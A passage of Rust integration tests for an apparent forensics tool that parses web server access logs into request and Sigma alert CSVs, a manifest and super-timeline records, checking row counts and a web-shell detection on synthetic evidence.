            .join("\n")
    };
    let r = run(&["parse-file", "web-access-logs", "--rule-notices"]);
    assert_eq!(r.code, 0, "{}", r.all());
    assert!(r.stdout.contains("Start time:"), "{}", r.stdout);
    assert!(
        r.stdout.contains("# IIS rule sources and validation"),
        "{}",
        r.stdout
    );
    let iis = run(&["parse-file", "iis", "--rule-notices"]);
    assert_eq!(iis.code, 0, "{}", iis.all());
    assert_eq!(notices(&r.stdout), notices(&iis.stdout));
}

#[test]
fn auto_parse_saves_requests_and_alerts_and_super_timeline_adds_the_alerts() {
    let dir = tempfile::tempdir().unwrap();
    let evidence = dir.path().join("evidence");
    std::fs::create_dir_all(evidence.join("HOST1/C/Windows/System32")).unwrap();
    std::fs::create_dir_all(evidence.join("HOST2/C/Windows/System32")).unwrap();
    copy_tree(&fixture("lab/C"), &evidence.join("HOST1/C"));
    std::fs::create_dir_all(evidence.join("HOST1/C/Apache22")).unwrap();
    copy_tree(
        &fixture("synthetic/C/Apache24"),
        &evidence.join("HOST1/C/Apache22"),
    );
    let output = dir.path().join("parsed");
    let timeline = dir.path().join("timeline.jsonl");
    let r = run(&[
        "auto-parse",
        "-d",
        evidence.to_str().unwrap(),
        "-o",
        output.to_str().unwrap(),
        "-j",
        timeline.to_str().unwrap(),
        "--sigma",
        "-K",
        "-q",
    ]);
    assert_eq!(r.code, 0, "{}", r.all());

    let category = output.join("HOST1/NetworkActivity");
    let (header, rows) = csv_rows(&category.join("WebAccessLogs-Requests.csv"));
    assert_eq!(header[..3], ["Comp", "Timestamp", "TimeZoneOffset"]);
    assert_eq!(rows.len(), 30 * 10 + 18 + 2 + 2 + 3 + 4 + 3 + 24);
    assert!(rows.iter().all(|r| r["Comp"] == "HOST1"));
    let tunnel = rows
        .iter()
        .find(|r| {
            r["SourceFile"] == "./HOST1/C/nginx-1.30.6/logs/access.log" && r["SourceLine"] == "23"
        })
        .unwrap();
    assert_eq!(tunnel["Server"], "Nginx");
    assert_eq!(tunnel["URIStem"], "/tunnel.jsp");
    // The problems of a line are joined in CSV.
    assert!(
        rows.iter()
            .any(|r| r["Problems"].starts_with("Not an access log line: "))
    );
    let (_, alerts) = csv_rows(&category.join("WebAccessLogs-SigmaAlerts.csv"));
    assert!(alerts.len() > 100);
    assert!(
        !output
            .join("HOST2/NetworkActivity/WebAccessLogs-Requests.csv")
            .exists()
    );

    let manifest: Value =
        serde_json::from_str(&std::fs::read_to_string(output.join("manifest.json")).unwrap())
            .unwrap();
    let task = |comp: &str| {
        manifest["Tasks"]
            .as_array()
            .unwrap()
            .iter()
            .find(|t| {
                t["Artifact"] == "web-access-logs"
                    && t["Purpose"] == "artifact"
                    && t["Comp"] == comp
            })
            .unwrap()
            .clone()
    };
    let host1 = task("HOST1");
    assert_eq!(host1["Category"], "NetworkActivity");
    assert_eq!(host1["Status"], "succeeded", "{host1}");
    assert_eq!(host1["OutputFiles"].as_array().unwrap().len(), 2);
    assert!(
        host1["Command"]
            .as_array()
            .unwrap()
            .iter()
            .any(|a| a == "--sigma")
    );
    assert_eq!(task("HOST2")["Status"], "skipped");

    let combined: Vec<Value> = std::fs::read_to_string(&timeline)
        .unwrap()
        .lines()
        .map(|line| serde_json::from_str(line).unwrap())
        .filter(|record: &Value| record["Artifact"] == "web-access-logs")
        .collect();
    assert_eq!(combined.len(), rows.len() + alerts.len());

    for (extra, expected) in [
        (None, alerts.len()),
        (
            Some("--include-web-requests"),
            alerts.len() + rows.len() - 11,
        ),
    ] {
        let out = dir.path().join("super.jsonl");
        let mut args = vec![
            "super-timeline",
            "--no-compression",
            "-d",
            output.to_str().unwrap(),
            "--artifact",
            "web-access-logs",
            "-o",
            out.to_str().unwrap(),
            "-t",
            "jsonl",
            "-C",
            "-K",
            "-q",
        ];
        args.extend(extra);
        let r = run(&args);
        assert_eq!(r.code, 0, "{}", r.all());
        if extra.is_none() {
            assert!(
                r.all().contains(&format!(
                    "Apache, Nginx and Tomcat requests left out (add --include-web-requests): {}",
                    rows.len() - 11
                )),
                "{}",
                r.all()
            );
        }
        let events: Vec<Value> = std::fs::read_to_string(&out)
            .unwrap()
            .lines()
            .map(|line| serde_json::from_str(line).unwrap())
            .collect();
        assert_eq!(events.len(), expected);
        let shell = events
            .iter()
            .find(|e| {
                e["TimestampType"] == "Windows Webshell Strings"
                    && e["SourceFile"] == "./HOST1/C/nginx-1.30.6/logs/access.log"
                    && e["Path"] == "/uploads/shell.php"
            })
            .unwrap();
        assert_eq!(shell["Timestamp"], "2026-12-26T14:06:47.000000000Z");
        assert_eq!(shell["Details"]["TimeRole"], "web_detection");
        if extra.is_some() {
            assert!(
                events
                    .iter()
                    .any(|e| e["TimestampType"] == "Tomcat HTTP request")
            );
        }
    }
}
